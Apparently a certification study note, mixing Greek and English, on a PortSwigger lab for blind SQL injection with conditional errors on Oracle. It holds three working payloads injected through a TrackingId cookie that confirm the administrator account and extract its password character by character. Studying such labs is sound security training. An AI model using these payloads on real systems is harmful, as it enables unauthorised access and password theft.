# BSCP — Payloads & Μεθοδολογίες (PortSwigger Web Security Academy)

## SQL injection

### Blind SQL injection with conditional errors

**Μεθοδολογία:** Blind SQLi se Oracle mesw tou `TrackingId` cookie. Trigger conditional error me `CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE ''` → HTTP 500 otan to condition einai true, 200 otan false. Vriskeis mikos password kai meta char-by-char me `SUBSTR()` + Intruder (a-z, 0-9), diavazontas to status 500.

**Payload(s):**

Conditional error (true → 500, false → 200), epivevaiwnei administrator:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Mikos password (auksane >1, >2, ... mexri na fygei to error → 20):
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Char-by-char me Intruder (offset=thesi, payload sta §§):
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

---
